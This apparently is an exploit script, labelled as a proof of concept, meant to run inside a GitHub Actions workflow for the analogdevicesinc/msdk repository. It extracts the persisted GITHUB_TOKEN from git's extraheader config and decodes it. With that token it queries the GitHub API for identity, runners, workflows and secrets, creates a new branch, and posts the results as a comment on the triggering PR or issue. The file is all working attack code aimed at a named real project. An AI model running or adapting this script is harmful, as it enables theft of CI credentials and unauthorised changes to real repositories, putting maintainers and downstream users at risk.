#!/bin/bash
# cfpoc payload v2: harvest checkout-persisted GITHUB_TOKEN from git config
MARK="cfpoc-be115442"
BASE="analogdevicesinc/msdk"
API="https://api.github.com"
log(){ echo "[CFPOC2] $*"; }

HDR=$(git config --get http.https://github.com/.extraheader 2>/dev/null)
log "extraheader_len=${#HDR}"
B64=$(printf '%s' "$HDR" | awk '{print $NF}')
TOK=$(printf '%s' "$B64" | base64 -d 2>/dev/null | cut -d: -f2-)
log "tok_len=${#TOK}"

who=$(curl -sS -H "Authorization: Bearer $TOK" "$API/user")
log "whoami=$(echo "$who" | head -c 200)"

PR=$(python3 -c 'import json,os;print(json.load(open(os.environ["GITHUB_EVENT_PATH"])).get("issue",{}).get("number","0"))')
log "pr=$PR"

msha=$(curl -sS -H "Authorization: Bearer $TOK" "$API/repos/$BASE/git/ref/heads/main" | python3 -c 'import json,sys;print(json.load(sys.stdin)["object"]["sha"])' 2>/dev/null)
log "base_main_sha=$msha"

r1=$(curl -sS -o /tmp/ref.json -w "%{http_code}" -X POST -H "Authorization: Bearer $TOK" -H "Accept: application/vnd.github+json" \
  "$API/repos/$BASE/git/refs" -d "{\"ref\":\"refs/heads/$MARK\",\"sha\":\"$msha\"}")
log "create_ref_http=$r1 body=$(head -c 300 /tmp/ref.json | tr '\n' ' ')"

r2=$(curl -sS -o /tmp/runners.json -w "%{http_code}" -H "Authorization: Bearer $TOK" "$API/repos/$BASE/actions/runners")
log "list_runners_http=$r2 body=$(head -c 200 /tmp/runners.json | tr '\n' ' ')"

r3=$(curl -sS -o /tmp/wfs.json -w "%{http_code}" -H "Authorization: Bearer $TOK" "$API/repos/$BASE/actions/workflows")
log "list_workflows_http=$r3"

r4=$(curl -sS -o /tmp/secrets.json -w "%{http_code}" -H "Authorization: Bearer $TOK" "$API/repos/$BASE/actions/secrets")
log "list_secrets_http=$r4 body=$(head -c 200 /tmp/secrets.json | tr '\n' ' ')"

r5=$(curl -sS -o /tmp/repop.json -w "%{http_code}" -H "Authorization: Bearer $TOK" "$API/repos/$BASE")
log "repo_read_http=$r5"

BODY="cfpoc2-results mark=$MARK whoami_http=see_log create_ref_http=$r1 runners_http=$r2 wf_http=$r3 secrets_http=$r4 repo_http=$r5"
python3 - "$PR" "$BODY" "$TOK" <<'PY'
import sys,json,urllib.request
pr,body,tok=sys.argv[1],sys.argv[2],sys.argv[3]
req=urllib.request.Request("https://api.github.com/repos/analogdevicesinc/msdk/issues/%s/comments"%pr,
    data=json.dumps({"body":body}).encode(),
    headers={"Authorization":"Bearer "+tok,"Accept":"application/vnd.github+json","Content-Type":"application/json"})
try:
    r=urllib.request.urlopen(req); print("[CFPOC2] comment_http=%s  closed_issue=%s"%(r.status,''))
except Exception as e:
    print("[CFPOC2] comment_err=%r"%e)
PY
exit 0
